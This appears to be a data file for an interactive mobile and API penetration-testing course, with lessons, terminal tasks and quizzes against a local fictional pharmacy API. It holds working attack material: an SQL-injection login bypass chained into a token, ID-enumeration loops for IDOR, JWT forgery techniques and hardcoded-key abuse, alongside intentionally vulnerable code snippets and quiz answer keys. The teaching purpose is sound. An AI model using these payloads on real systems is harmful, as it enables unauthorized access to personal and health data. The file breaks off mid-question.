// Line 6 · API & Backend. Loaded by app.js when you open a Line 6 station.
// Every output on this line was captured from the practice API in lab/juniper_api.py (fictional Juniper Pharmacy).
// Start it with: python3 lab/juniper_api.py   then   API=http://127.0.0.1:5000

// ─────────────── Base URL Bay (optional) · Proxy Place · BOLA Blvd · JWT Walk ───────────────
METRO_FILL({
  stations: {
    "a-recon": {
      brief: `
<p>The exam is black box: <b>binaries only, no API docs, no credentials</b>. Before you attack an API you need three things, and all of them are inside the apps: the <b>base URL</b>, the <b>endpoints</b>, and the <b>auth scheme</b>.</p>
<h3>Where to look</h3>
<pre>$ cat /etc/hosts                                         # lab backends are reached by hostname
127.0.0.1   localhost
10.10.5.20  api.juniper.example

$ grep -rhoE "https?://[A-Za-z0-9.:/_-]+" juniper_src/ | grep -v schemas.android | sort -u
http://api.juniper.example:5000/

$ grep -rhoE '@(GET|POST|PUT|DELETE)\\("[^"]+"\\)' juniper_src/sources/ | sort -u       # Retrofit endpoints
@GET("api/user/{id}")
@GET("api/v1/log")
@GET("api/v1/orders")
@POST("api/login")

$ grep -rn -E "x-api-key|Authorization|Bearer" juniper_src/sources/ | head -3
juniper_src/sources/com/example/juniper/net/Api.java:22:    @Headers({"x-api-key: jp_android_5f2c81d9a4e7"})</pre>
<p>For the IPAs, the same hunt is <code>strings -n 8 &lt;binary&gt; | grep -iE 'https?://|key|token'</code> (iOS Spur). Then send one <b>baseline</b> request to see how the API answers without and with credentials:</p>
<pre>$ API=http://127.0.0.1:5000                                    # your practice lab
$ curl -s "$API/api/v1/orders?user_id=7"
{"error":"missing api key"}
$ curl -s -H 'x-api-key: jp_android_5f2c81d9a4e7' "$API/api/v1/orders?user_id=7"
{"orders":[{"date":"2026-01-09","id":102,"item":"Inhaler, 200 doses"},{"date":"2026-02-02","id":104,"item":"Blood pressure monitor"}],"user_id":7}</pre>
<div class="callout key"><b>Key idea:</b> the error message tells you what is missing ("missing api key", "missing or bad token", "login required"). Read it, then go and find that item in the binaries.</div>
<div class="callout tip"><b>Exam tip:</b> don't count on <code>jq</code> in a lab. To pull one field out of JSON, use <code>grep -o '"token":"[^"]*"' | cut -d'"' -f4</code> or <code>python3 -c "import sys,json; print(json.load(sys.stdin)['token'])"</code>.</div>
<div class="callout ride"><b>Ride it (Lab Depot + InsecureBankv2, 20 minutes):</b> start the Juniper API from the Lab Depot. Without reading its source, call each endpoint with no credentials and write down the error. Then find InsecureBankv2's server address and port in its code and preferences.</div>
<p class="src">Read more: <a href="https://owasp.org/API-Security/editions/2023/en/0x11-t10/" target="_blank" rel="noopener">OWASP API Security Top 10 (2023)</a> · MASTG-TEST-0013 (hardcoded keys)</p>`,
      tasks: [
        {
          type: "term",
          prompt: "Your shell has <code>API=http://127.0.0.1:5000</code>. <b>Call <code>/api/v1/orders?user_id=7</code> with the header <code>x-api-key: jp_android_5f2c81d9a4e7</code></b>.",
          accept: [/^curl( -[sik]+)* -H ["']x-api-key: ?jp_android_5f2c81d9a4e7["']( -[sik]+)* ["']?\$API\/api\/v1\/orders\?user_id=7["']?$/i, /^curl( -[sik]+)* ["']?\$API\/api\/v1\/orders\?user_id=7["']?( -[sik]+)* -H ["']x-api-key: ?jp_android_5f2c81d9a4e7["']$/i],
          hint: "<code>curl -s -H 'x-api-key: &lt;key&gt;' \"$API/api/v1/orders?user_id=7\"</code>. Quote the URL, because <code>?</code> is special in the shell.",
          solution: "curl -s -H 'x-api-key: jp_android_5f2c81d9a4e7' \"$API/api/v1/orders?user_id=7\"",
          out: '{"orders":[{"date":"2026-01-09","id":102,"item":"Inhaler, 200 doses"},{"date":"2026-02-02","id":104,"item":"Blood pressure monitor"}],"user_id":7}',
          e: "One static key, and you can read user 7's orders. The key ships in the APK, so this is already a finding: the key identifies the app, not the user (BOLA Blvd).",
        },
        { type: "mcq", id: "a-recon.1" },
        { type: "mcq", id: "a-recon.2" },
        { type: "mcq", id: "a-recon.3" },
        { type: "mcq", id: "a10" },
      ],
    },

    "a-proxy": {
      brief: `
<p>[[Burp Suite|burp]] sits between the app and the server, so you can <b>see</b> every request (HTTP history), <b>replay and edit</b> one (Repeater) and <b>automate</b> variations (Intruder, which is slow in Community edition).</p>
<table class="t">
<tr><th>Step</th><th>Where</th></tr>
<tr><td>Listener on <code>127.0.0.1:8080</code></td><td>Proxy → Proxy settings</td></tr>
<tr><td>Emulator proxy <code>10.0.2.2:8080</code></td><td><code>adb shell settings put global http_proxy 10.0.2.2:8080</code></td></tr>
<tr><td>Trust Burp's CA</td><td>System store (CA Crossing)</td></tr>
<tr><td>Find the request</td><td>Proxy → HTTP history, filter by host</td></tr>
<tr><td>Edit and resend</td><td>Right-click → Send to Repeater (Ctrl+R)</td></tr>
</table>
<p>Curl requests can go through Burp too, which is handy for keeping everything in one history:</p>
<pre>$ curl -s -x http://127.0.0.1:8080 -k -H 'x-api-key: jp_android_5f2c81d9a4e7' "$API/api/v1/orders?user_id=2"</pre>
<p><code>-x</code> sets the proxy. <code>-k</code> accepts Burp's certificate for https URLs.</p>
<div class="callout key"><b>Key idea:</b> the proxy is a <b>tool</b>, not a finding. Its job is to show you the requests, so you can ask of each one: who is this user, and is the server checking that they may do this?</div>
<div class="callout tip"><b>Exam tip:</b> Burp Community's Intruder is throttled. For walking numeric IDs, a <code>for</code> loop with curl is faster (BOLA Blvd).</div>
<div class="callout ride"><b>Ride it (InsecureBankv2, 25 minutes):</b> proxy its traffic through Burp, log in, send the login request to Repeater, and change one field at a time to see how the server reacts.</div>
<p class="src">Read more: <a href="https://portswigger.net/burp/documentation/desktop/tools/repeater" target="_blank" rel="noopener">Burp Repeater</a> · MASTG-TEST-0019 (Data Encryption on the Network)</p>`,
      tasks: [
        {
          type: "match",
          prompt: "Match each Burp tool to its job.",
          pairs: [
            ["Proxy → HTTP history", "See every request the app sent"],
            ["Repeater", "Edit one request and resend it by hand"],
            ["Intruder", "Send many variations automatically"],
            ["Decoder", "Base64, URL and hex encode/decode"],
            ["Proxy listener", "The address and port the app connects to"],
          ],
          e: "History to find it, Repeater to probe it, Intruder (or a curl loop) to sweep it.",
        },
        { type: "mcq", id: "a-proxy.1" },
        { type: "mcq", id: "a-proxy.2" },
        { type: "mcq", id: "a6" },
        { type: "mcq", id: "a9" },
      ],
    },

    "a-bola": {
      brief: `
<p><b>BOLA</b> (Broken Object Level Authorization, OWASP API1:2023), also called <b>IDOR</b>: the server returns an object because you asked for its ID, without checking that it is <b>yours</b>. It is the most common API bug, so make it a habit: <b>once you hold any token or key, iterate every numeric ID you see</b>.</p>
<pre>$ for i in $(seq 1 11); do printf '%s ' "$i"; curl -s -H "Authorization: Bearer $TOKEN" "$API/api/user/$i"; echo; done
1 {"dob":"1979-02-14","full_name":"Nora Adler","id":1}
2 {"dob":"1990-06-30","full_name":"Bea Okafor","id":2}
…
7 {"dob":"1972-12-05","full_name":"Hana Mweru","id":7}
…
10 {"dob":"2001-10-11","full_name":"Piet Quill","id":10}
11 {"error":"no such user"}</pre>
<p>The token belongs to user 1, yet every user's record comes back. Two common shapes of the bug:</p>
<table class="t">
<tr><th>Shape</th><th>Why it breaks</th></tr>
<tr><td>Token checked, owner not</td><td>"Is this a valid token?" yes. "Is it for user 7?" never asked</td></tr>
<tr><td>Static API key only</td><td>The key is the same in every copy of the app, so it identifies the <b>app</b>, not the user</td></tr>
</table>
<div class="callout key"><b>Key idea:</b> the fix is server-side: take the user from the token (<code>sub</code>), and allow object 7 only if it belongs to that user (or the role permits it). Never trust an ID the client sends as proof of ownership.</div>
<div class="callout tip"><b>Exam tip:</b> the toolkit's <code>05_api.sh idor 'URL with {ID}' 1 50 -H 'Header: v'</code> does this loop for you and shows the status, size and a preview for each ID.</div>
<div class="callout ride"><b>Ride it (Lab Depot, 15 minutes):</b> use the static API key to list the orders of users 1 to 10. Find which users bought a medical device, then get their dates of birth with the JWT from Login Loop.</div>
<p class="src">Read more: <a href="https://owasp.org/API-Security/editions/2023/en/0xa1-broken-object-level-authorization/" target="_blank" rel="noopener">API1:2023 BOLA</a> · <a href="https://owasp.org/www-project-mobile-top-10/" target="_blank" rel="noopener">M3 Insecure Authentication/Authorization</a></p>`,
      tasks: [
        {
          type: "spot",
          prompt: "The Juniper server's user endpoint. <b>Tap the line where the missing check should be.</b>",
          file: "juniper_api.py",
          lines: [
            "@app.get(\"/api/user/<int:uid>\")",
            "def user(uid):",
            "    if not jwt_check():",
            "        return jsonify(error=\"missing or bad token\"), 401",
            "    row = db().execute(\"SELECT id, full_name, dob FROM users WHERE id = ?\", (uid,)).fetchone()",
            "    return (jsonify(dict(row)), 200) if row else (jsonify(error=\"no such user\"), 404)",
          ],
          bugs: {
            4: "<b>The object is loaded for any <code>uid</code>.</b> Between the token check and this query, the server must compare <code>uid</code> with the token's <code>sub</code> (or check the role). Without that, any valid token reads every user: BOLA.",
          },
          notes: {
            2: "The token IS checked. Authentication is present. Authorization is what's missing.",
            5: "Returning 404 for a missing user is fine. It even helps you see where the IDs end.",
          },
          e: "Authentication (who are you?) is not authorization (may you see THIS?). BOLA lives in that gap.",
        },
        { type: "mcq", id: "a-bola.1" },
        { type: "mcq", id: "a-bola.2" },
        { type: "mcq", id: "a-bola.3" },
        { type: "mcq", id: "a14" },
      ],
    },

    "a-jwt": {
      brief: `
<p>A <b>JWT</b> is three Base64url parts joined by dots: <code>header.payload.signature</code>. The header and payload are <b>readable by anyone</b>. The signature only stops <b>changes</b>, and only if the server checks it.</p>
<pre>$ echo "$TOKEN" | cut -d. -f1,2
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOjEsInVzZXIiOiJuLmFkbGVyIiwicm9sZSI6InBoYXJtYWNpc3QiLCJpYXQiOjE3OTY0MTk4OTh9
$ python3 -c "import base64,sys; p=sys.argv[1].split('.')[1]; print(base64.urlsafe_b64decode(p + '=' * (-len(p) % 4)).decode())" "$TOKEN"
{"sub":1,"user":"n.adler","role":"pharmacist","iat":1796419898}</pre>
<p>Plain <code>base64 -d</code> often fails on JWTs, because Base64url uses <code>-</code> and <code>_</code> and drops the <code>=</code> padding. The python line fixes both.</p>
<table class="t">
<tr><th>Attack</th><th>Works when the server…</th></tr>
<tr><td>Change <code>role</code> or <code>sub</code></td><td>doesn't verify the signature at all</td></tr>
<tr><td><code>"alg":"none"</code>, empty signature</td><td>trusts the header's choice of algorithm</td></tr>
<tr><td>Crack the HS256 secret offline</td><td>signs with a weak secret (then you can forge any token)</td></tr>
<tr><td>Reuse an old token</td><td>doesn't check <code>exp</code>, or doesn't revoke at logout</td></tr>
</table>
<div class="callout key"><b>Key idea:</b> never put secrets in a JWT payload, because it is only encoded. And a valid signature proves the token is <b>authentic</b>, not that the caller may touch <b>object 7</b>. That's still BOLA.</div>
<div class="callout ride"><b>Ride it (Lab Depot, 15 minutes):</b> get a token from Juniper's login, decode its payload with the python line, change <code>"sub":1</code> to <code>2</code>, re-encode it without re-signing, and send it. The server should reject it. That shows the signature IS checked here, and the IDOR is the real bug.</div>
<p class="src">Read more: <a href="https://www.rfc-editor.org/rfc/rfc7519" target="_blank" rel="noopener">RFC 7519 (JWT)</a> · <a href="https://www.rfc-editor.org/rfc/rfc8725" target="_blank" rel="noopener">RFC 8725 (JWT best practices)</a> · <a href="https://owasp.org/API-Security/editions/2023/en/0xa2-broken-authentication/" target="_blank" rel="noopener">API2:2023 Broken Authentication</a></p>`,
      tasks: [
        {
          type: "spot",
          prompt: "A fictional Fenwick Bank API checks tokens like this (Python, PyJWT). <b>Tap the 2 lines that let an attacker forge a token.</b>",
          file: "auth.py",
          lines: [
            "import jwt",
            "SECRET = \"secret123\"",
            "def current_user(request):",
            "    token = request.headers[\"Authorization\"].removeprefix(\"Bearer \")",
            "    claims = jwt.decode(token, options={\"verify_signature\": False})",
            "    if claims.get(\"exp\", 0) < time.time():",
            "        raise Unauthorized(\"expired\")",
            "    return claims[\"sub\"]",
          ],
          bugs: {
            1: "<b>A short, guessable signing secret.</b> Even once verification is switched on, one captured token is enough to crack <code>secret123</code> offline and sign any claims.",
            4: "<b>The signature is never verified.</b> Any payload, with any <code>sub</code>, is accepted. Use <code>jwt.decode(token, KEY, algorithms=[\"HS256\"])</code>.",
          },
          notes: {
            3: "Reading the bearer token from the header is normal.",
            5: "Checking <code>exp</code> is good, but it means nothing if the token can be forged.",
            7: "Using <code>sub</code> as the user ID is right, once the token is verified.",
          },
          e: "Verify the signature with a pinned algorithm list and a strong key, then trust the claims. Never the other way round.",
        },
        { type: "mcq", id: "a-jwt.1" },
        { type: "mcq", id: "a-jwt.2" },
        { type: "mcq", id: "a-jwt.3" },
        { type: "mcq", id: "a2" },
        { type: "mcq", id: "a12" },
      ],
    },
  },

  questions: [
    {
      id: "a-recon.1", d: "api",
      q: "In an offline lab you found `api.ledgerly.example` in an APK's strings. curl says \"Could not resolve host\". Where should you look FIRST?",
      o: [
        "Ask the proctor for the API documentation",
        "`/etc/hosts` on the lab machine",
        "A public DNS lookup, because the lab has internet access through Burp",
        "The app's `res/values/colors.xml`",
      ],
      a: 1,
      x: [
        "It's a black-box test. You get the binaries and nothing else.",
        "Correct. Lab backends are reached by hostname, and `/etc/hosts` maps them. If the name is missing, the binaries may hold an IP instead.",
        "There is no internet inside the lab, with or without Burp.",
        "Colours are not network configuration.",
      ],
      e: "`cat /etc/hosts` is part of the first 30 minutes of recon.",
    },
    {
      id: "a-recon.2", d: "api", k: "text", ci: true,
      q: "From this jadx grep, type the header NAME the app uses for its API key.",
      out: "$ grep -rn -iE \"apikey|api-key|x-.*key\" orbit_src/sources/com/example/orbit/net/\nOrbitApi.java:31:    @Headers({\"X-Orbit-Key: or_and_31b8e0c4f7a2\", \"Accept: application/json\"})\nOrbitApi.java:34:    @GET(\"v2/members/{id}\")",
      ans: ["X-Orbit-Key"],
      e: "In `@Headers({\"Name: value\"})`, the name is before the colon. You will need both: `curl -H 'X-Orbit-Key: or_and_31b8e0c4f7a2' …`. HTTP header names are not case-sensitive.",
    },
    {
      id: "a-recon.3", d: "api",
      q: "With no jq, which command extracts the `token` value from `{\"token\":\"eyJ…\",\"user_id\":1}`?",
      o: [
        "`jq -r .token`",
        "`cut -d: -f2`",
        "`awk -F, '{print $token}' | tr -d '\"{}' | sed 's/token://'`",
        "`grep -o '\"token\":\"[^\"]*\"' | cut -d'\"' -f4`",
      ],
      a: 3,
      x: [
        "Don't count on jq: many labs don't have it.",
        "This gives `\"eyJ…\",\"user_id\"`, with quotes and the next key mixed in.",
        "`$token` is just `$0` (the whole line) in awk, so after the clean-up you still get `eyJ…,user_id:1`, which is not the exact token.",
        "Correct. grep isolates the pair, and the 4th double-quote-separated field is the value.",
      ],
      e: "Or with python3: `python3 -c \"import sys,json; print(json.load(sys.stdin)['token'])\"`.",
    },
    {
      id: "a-proxy.1", d: "api",
      q: "You want Burp's HTTP history to also show the requests you send from the host with curl. Which option does that?",
      o: [
        "`curl -x http://127.0.0.1:8080 -k …`",
        "`curl --burp …`",
        "`curl -H 'Proxy: burp' …`",
        "Nothing. Burp only sees emulator traffic",
      ],
      a: 0,
      x: [
        "Correct. `-x` routes the request through the proxy, and `-k` accepts Burp's certificate for https.",
        "There is no such curl option.",
        "A header doesn't route anything.",
        "Burp is a normal HTTP proxy for any client.",
      ],
      e: "Keeping curl in Burp's history means Repeater is one click away.",
    },
    {
      id: "a-proxy.2", d: "api",
      q: "Burp's history shows the app's login request, but the app shows \"network error\" and nothing else appears. What is the MOST likely cause?",
      o: [
        "Burp's listener is on the wrong network card",
        "The emulator's clock is wrong",
        "The app rejects Burp's certificate",
        "The server is down, so the app gave up after the first request timed out",
      ],
      a: 2,
      x: [
        "If the listener were wrong, nothing at all would appear in history.",
        "Possible, but rare, and it would also break normal browsing.",
        "Correct. A CONNECT or handshake shows up, then TLS fails: install the CA in the system store (CA Crossing), or bypass pinning.",
        "The request never reached the server, so this doesn't fit what you see.",
      ],
      e: "A connection that appears and then fails at the handshake almost always means a trust problem.",
    },
    {
      id: "a-bola.1", d: "api",
      q: "Calloway Health's API requires `Authorization: Bearer <token>` on `GET /api/records/{id}`, and it verifies the token signature. With your own token, `/api/records/1043` returns another patient's record. What is the PRIMARY flaw?",
      o: [
        "Broken authentication: the token signature can be forged",
        "Missing rate limiting on the records endpoint",
        "BOLA: no check that record 1043 is yours",
        "The token is sent in a header instead of a cookie",
      ],
      a: 2,
      x: [
        "The scenario says the signature IS verified. Your token is valid. It just shouldn't open this record.",
        "True but unrelated. Rate limiting doesn't stop a single unauthorized read.",
        "Correct. Authenticated, but not authorized for that object (API1:2023).",
        "Headers are the normal place for bearer tokens.",
      ],
      e: "Valid token plus someone else's object means BOLA.",
    },
    {
      id: "a-bola.2", d: "api", k: "text",
      q: "This is your IDOR loop on the practice API. Type the date of birth of the user who has an order for an inhaler (YYYY-MM-DD).",
      out: "$ curl -s -H 'x-api-key: jp_android_5f2c81d9a4e7' \"$API/api/v1/orders?user_id=7\"\n{\"orders\":[{\"date\":\"2026-01-09\",\"id\":102,\"item\":\"Inhaler, 200 doses\"},{\"date\":\"2026-02-02\",\"id\":104,\"item\":\"Blood pressure monitor\"}],\"user_id\":7}\n$ curl -s -H \"Authorization: Bearer $TOKEN\" \"$API/api/user/7\"\n{\"dob\":\"1972-12-05\",\"full_name\":\"Hana Mweru\",\"id\":7}",
      ans: ["1972-12-05"],
      e: "The orders endpoint ties the inhaler to user 7, and the user endpoint gives user 7's `dob`. Joining two APIs by ID is a typical exam chain. Write the date exactly as `YYYY-MM-DD`.",
    },
    {
      id: "a-bola.3", d: "api",
      q: "Which fix BEST closes the BOLA in `GET /api/v1/orders?user_id=N`, which today accepts any N with the app's static `x-api-key`?",
      o: [
        "Rotate the API key every release",
        "Change the IDs to random UUIDs",
        "Per-user tokens, and only the owner's orders",
        "Hide the endpoint name from the APK with obfuscation",
      ],
      a: 2,
      x: [
        "The new key ships in the next APK and is extracted again.",
        "That makes IDs harder to guess, but anyone who learns an ID still gets in. It's not an authorization check.",
        "Correct. Identify the user from their own token, and authorize the object against that user, on the server.",
        "The endpoint is visible in traffic anyway, and hiding it doesn't add a check.",
      ],
      e: "The fix for BOLA is an ownership check on the server, never hiding or guessing.",
    },
    {
      id: "a-jwt.1", d: "api", k: "text",
      q: "Decode this JWT's payload and type the value of the `role` claim.",
      out: "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOjQsInVzZXIiOiJtLnZvc3MiLCJyb2xlIjoiYmV0YS10ZXN0ZXIifQ.dGVzdHNpZ25hdHVyZQ",
      ans: ["beta-tester"],
      e: "The payload (2nd part) decodes to `{\"sub\":4,\"user\":\"m.voss\",\"role\":\"beta-tester\"}`. Use `python3 -c \"import base64,sys; p=sys.argv[1].split('.')[1]; print(base64.urlsafe_b64decode(p+'='*(-len(p)%4)).decode())\" '<jwt>'`.",
    },
    {
      id: "a-jwt.2", d: "api",
      q: "Fenwick Bank's JWT payload includes `\"pin\":\"4071\"` so the app can verify the PIN offline. What is the PRIMARY problem?",
      o: [
        "The token is too long for an HTTP header",
        "Anyone with the token can read the PIN",
        "HS256 can't sign numbers",
        "The PIN should be stored in the JWT header instead",
      ],
      a: 1,
      x: [
        "Length is fine. Headers carry several kilobytes.",
        "Correct. Signing protects integrity, not confidentiality. Logs, proxies and malware can all read the PIN.",
        "Made up. The payload is signed as bytes.",
        "The header is encoded the same way. Still readable.",
      ],
      e: "Never put secrets in a JWT payload.",
    },
    {
      id: "a-jwt.3", d: "api", k: "two",
      q: "Which TWO server behaviours would let an attacker FORGE a token for another user?",
      o: [
        "Accepting tokens with `\"alg\":\"none\"` and an empty signature",
        "Rejecting tokens whose `exp` is in the past",
        "Signing HS256 tokens with a short dictionary-word secret",
        "Reading the user ID from the token's `sub` claim after verifying it",
      ],
      a: [0, 2],
      x: [
        "Correct. No signature is checked, so any payload is accepted.",
        "That is correct behaviour.",
        "Correct. Crack the secret offline from one token, then sign your own.",
        "That is the right way to identify the user.",
      ],
      e: "Forgery needs either no verification or a known key.",
    },
  ],
});

// ─────────────── Login Loop (optional) · Auth Alley · Cookie Jar Corner (optional) ───────────────
METRO_FILL({
  stations: {
    "a-sqli": {
      brief: `
<p>A good habit: <b>try a classic SQL injection on every login before anything else</b>, and keep brute force for last. If the server pastes your input into SQL, a quote changes the query.</p>
<pre>$ curl -s -X POST "$API/api/login" -H 'Content-Type: application/json' -d '{"username":"x","password":"y"}'
{"error":"invalid credentials"}

$ curl -s -X POST "$API/api/login" -H 'Content-Type: application/json' -d "{\\"username\\":\\"'\\",\\"password\\":\\"y\\"}"
{"detail":"near \\"y\\": syntax error","error":"database error"}             ← a quote breaks the SQL: injectable

$ curl -s -X POST "$API/api/login" -H 'Content-Type: application/json' -d "{\\"username\\":\\"' OR 1=1--\\",\\"password\\":\\"x\\"}"
{"token":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOjEs…","user_id":1}</pre>
<p>The server built this query:</p>
<pre>SELECT id, username, role FROM users WHERE username = '' OR 1=1--' AND password = 'x'</pre>
<p><code>OR 1=1</code> is always true, and <code>--</code> comments out the password check, so the first user (often an admin) is returned.</p>
<h3>Shell quoting without tears</h3>
<pre>$ cat &gt; sqli.json &lt;&lt;'EOF'
{"username":"' OR 1=1--","password":"x"}
EOF
$ TOKEN=$(curl -s -X POST "$API/api/login" -H 'Content-Type: application/json' -d @sqli.json | grep -o '"token":"[^"]*"' | cut -d'"' -f4)</pre>
<p>Putting the body in a file avoids fighting the shell over quotes. Variants to try: <code>admin'--</code>, <code>' OR '1'='1</code>, and the same payloads in the <b>password</b> field.</p>
<div class="callout key"><b>Key idea:</b> the chain is the point: <b>SQLi login → token → IDOR on numeric IDs → the value the question asks for</b>. Each step uses what the last one gave you.</div>
<div class="callout ride"><b>Ride it (Lab Depot, 15 minutes):</b> get a token from Juniper's login with SQL injection, using the file trick. Decode the token: which user and role did you become? Then use it on <code>/api/user/&lt;id&gt;</code>.</div>
<p class="src">Read more: MASTG-TEST-0025 (Injection Flaws) · <a href="https://owasp.org/www-community/attacks/SQL_Injection" target="_blank" rel="noopener">OWASP: SQL Injection</a></p>`,
      tasks: [
        {
          type: "spot",
          prompt: "Juniper's login handler. <b>Tap the line that makes the injection possible.</b>",
          file: "juniper_api.py",
          lines: [
            "@app.post(\"/api/login\")",
            "def login():",
            "    data = request.get_json(silent=True) or {}",
            "    u, p = str(data.get(\"username\", \"\")), str(data.get(\"password\", \"\"))",
            "    sql = f\"SELECT id, username, role FROM users WHERE username = '{u}' AND password = '{p}'\"",
            "    row = db().execute(sql).fetchone()",
            "    if not row:",
            "        return jsonify(error=\"invalid credentials\"), 401",
          ],
          bugs: {
            4: "<b>User input is pasted into the SQL with an f-string.</b> A quote in <code>username</code> ends the string, and <code>OR 1=1--</code> rewrites the logic. Fix: <code>execute(\"… WHERE username = ? AND password = ?\", (u, p))</code>.",
          },
          notes: {
            3: "Converting to str is fine. Validation alone wouldn't fix SQL built by concatenation.",
            5: "This runs the bad query. The root cause is on the line above.",
          },
          e: "Parameterized queries (<code>?</code> placeholders) are the fix. The database then treats input as data, never as SQL.",
        },
        { type: "mcq", id: "a-sqli.1" },
        { type: "mcq", id: "a-sqli.2" },
        { type: "mcq", id: "a-sqli.3" },
      ],
    },

    "a-auth": {
      brief: `
<p>Authentication on mobile has its own traps, because the app is a <b>public client</b>: it can't keep a secret. The exam's favourite topic here is <b>OAuth 2.0 for native apps</b>.</p>
<table class="t">
<tr><th>Flow</th><th>What happens</th><th>Verdict</th></tr>
<tr><td><b>Implicit</b></td><td>The access token comes back in the redirect URL (<code>#access_token=…</code>)</td><td>Leaks through redirects, browser history, logs, and any app that claims the redirect scheme. Deprecated</td></tr>
<tr><td><b>Auth Code + PKCE</b></td><td>The redirect carries a one-time <b>code</b>. The app swaps it for tokens and proves it started the flow with a <code>code_verifier</code></td><td><b>Recommended</b> (RFC 8252, RFC 9700)</td></tr>
</table>
<pre>PKCE in one picture
app:     code_verifier  = random 43-128 chars (kept in memory)
         code_challenge = BASE64URL(SHA256(code_verifier))   → sent with the login request
server:  … user logs in … redirect: quillnote://cb?code=AbC123
app:     POST /token  code=AbC123 &amp; code_verifier=…        → server checks SHA256(verifier) == challenge
attacker who stole only the code: has no verifier → no token</pre>
<h3>Other broken-auth classics</h3>
<ul>
<li><b>Session not revoked at logout</b>: the old token still works (try it after logging out).</li>
<li><b>Client-side auth decisions</b>: <code>isLoggedIn</code> flags or PIN checks only in the app (Frida Force).</li>
<li><b>Weak recovery</b>: password reset tokens that are short, guessable or never expire.</li>
<li><b>No re-authentication</b> for sensitive actions (changing the email, payments).</li>
</ul>
<div class="callout key"><b>Key idea:</b> a mobile app must never hold a client secret that matters, because anyone can extract it. PKCE replaces the secret with a per-login proof.</div>
<div class="callout ride"><b>Ride it (Lab Depot, 10 minutes):</b> log in to Juniper's portal, then reuse the same cookie after deleting it from your jar, or after logging in as another user. Does the server ever invalidate sessions? What would you write in the report?</div>
<p class="src">Read more: <a href="https://www.rfc-editor.org/rfc/rfc8252" target="_blank" rel="noopener">RFC 8252 (OAuth for native apps)</a> · <a href="https://www.rfc-editor.org/rfc/rfc7636" target="_blank" rel="noopener">RFC 7636 (PKCE)</a> · <a href="https://www.rfc-editor.org/rfc/rfc9700" target="_blank" rel="noopener">RFC 9700 (OAuth security BCP)</a> · MASTG-TEST-0017 (Confirm Credentials)</p>`,
      tasks: [
        {
          type: "order",
          prompt: "Put the Authorization Code + PKCE flow in order.",
          steps: [
            "App creates a random code_verifier and its SHA-256 code_challenge",
            "App opens the login page with the code_challenge",
            "User logs in, and the server redirects back with a one-time code",
            "App sends the code plus the code_verifier to the token endpoint",
            "Server checks SHA-256(verifier) = challenge, then issues tokens",
          ],
          e: "The verifier never leaves the app until the last step, so a stolen code is useless without it.",
        },
        { type: "mcq", id: "a-auth.1" },
        { type: "mcq", id: "a-auth.2" },
        { type: "mcq", id: "a-auth.3" },
        { type: "mcq", id: "a11" },
      ],
    },

    "a-cookie": {
      brief: `
<p>Web-style backends often use <b>session cookies</b> instead of tokens. Flask's default session cookie is <b>signed, not encrypted</b>: you can read it, but not change it without the secret key.</p>
<pre>$ curl -s -c jar.txt -X POST "$API/portal/login" -d 'username=b.okafor&amp;password=Bea-2024!'
{"ok":true}
$ cat jar.txt
# Netscape HTTP Cookie File
# https://curl.se/docs/http-cookies.html
# This file was generated by libcurl! Edit at your own risk.

#HttpOnly_127.0.0.1	FALSE	/	FALSE	0	session	eyJ1aWQiOjJ9.axMxSQ.1oXcxcVd_hnaabmwZu5WE8nCEqI</pre>
<p>The gotcha: curl writes HttpOnly cookies on lines that start with <code>#HttpOnly_</code>. A naive script that skips <code>#</code> comment lines <b>drops your session cookie</b>. curl itself handles it fine with <code>-b jar.txt</code>. When you need the raw value (for ffuf's <code>-b</code>), read the <code>Set-Cookie</code> header instead:</p>
<pre>$ curl -s -i -X POST "$API/portal/login" -d 'username=b.okafor&amp;password=Bea-2024!' | grep -i '^set-cookie'
Set-Cookie: session=eyJ1aWQiOjJ9.axMxSQ.1oXcxcVd_hnaabmwZu5WE8nCEqI; HttpOnly; Path=/

$ echo 'eyJ1aWQiOjJ9' | base64 -d; echo           # the first part is the readable payload
{"uid":2}

$ curl -s -b jar.txt "$API/portal/report"
{"items":12,"report":"weekly summary"}</pre>
<div class="callout key"><b>Key idea:</b> signed means <b>tamper-evident, not secret</b>. Don't store sensitive data in it. If the server's secret key is weak or hardcoded (Juniper's is), an attacker can forge any session.</div>
<div class="callout tip"><b>Exam tip:</b> <code>-c jar.txt</code> saves cookies and <code>-b jar.txt</code> sends them. Use <code>-b 'session=…'</code> with the literal value for tools that don't read jars.</div>
<div class="callout ride"><b>Ride it (Lab Depot, 10 minutes):</b> log in to the portal as two different users, save each jar, and compare the readable part of each cookie. Then call <code>/portal/report</code> with each jar.</div>
<p class="src">Read more: <a href="https://curl.se/docs/http-cookies.html" target="_blank" rel="noopener">curl: HTTP cookies</a> · <a href="https://flask.palletsprojects.com/en/stable/quickstart/#sessions" target="_blank" rel="noopener">Flask sessions</a></p>`,
      tasks: [
        {
          type: "term",
          prompt: "Log in to the portal (<code>username=b.okafor</code>, <code>password=Bea-2024!</code>) with a form POST and <b>save the cookies to <code>jar.txt</code></b>.",
          accept: [/^curl( -s)? -c jar\.txt( -s)? -X POST ["']?\$API\/portal\/login["']? -d ['"]username=b\.okafor&password=Bea-2024!['"]$/i, /^curl( -s)? -c jar\.txt( -s)? (-X POST )?-d ['"]username=b\.okafor&password=Bea-2024!['"] ["']?\$API\/portal\/login["']?$/i],
          hint: "<code>curl -s -c jar.txt -X POST \"$API/portal/login\" -d 'username=…&amp;password=…'</code>. Use single quotes around the body because of the <code>!</code>.",
          solution: "curl -s -c jar.txt -X POST \"$API/portal/login\" -d 'username=b.okafor&password=Bea-2024!'",
          out: '{"ok":true}',
          e: "<code>-c</code> writes the cookie jar, <code>-d</code> sends a form body (and implies POST). Single quotes stop bash from treating <code>!</code> as history expansion.",
        },
        { type: "mcq", id: "a-cookie.1" },
        { type: "mcq", id: "a-cookie.2" },
        { type: "mcq", id: "a-cookie.3" },
      ],
    },
  },

  questions: [
    {
      id: "a-sqli.1", d: "api",
      q: "Lantern Rx's login API answers `{\"error\":\"database error\",\"detail\":\"unrecognized token: \\\"'\\\"\"}` when the username is a single quote. What should you try NEXT?",
      o: [
        "Brute-force the admin password with a large wordlist",
        "An auth-bypass payload such as `' OR 1=1--` in the username",
        "Report a low-severity verbose error message and move on to the next app",
        "Switch to testing the app's root detection",
      ],
      a: 1,
      x: [
        "Brute force is slow and noisy. It is a last resort.",
        "Correct. The SQL error confirms the input reaches the query, so try the classic bypass.",
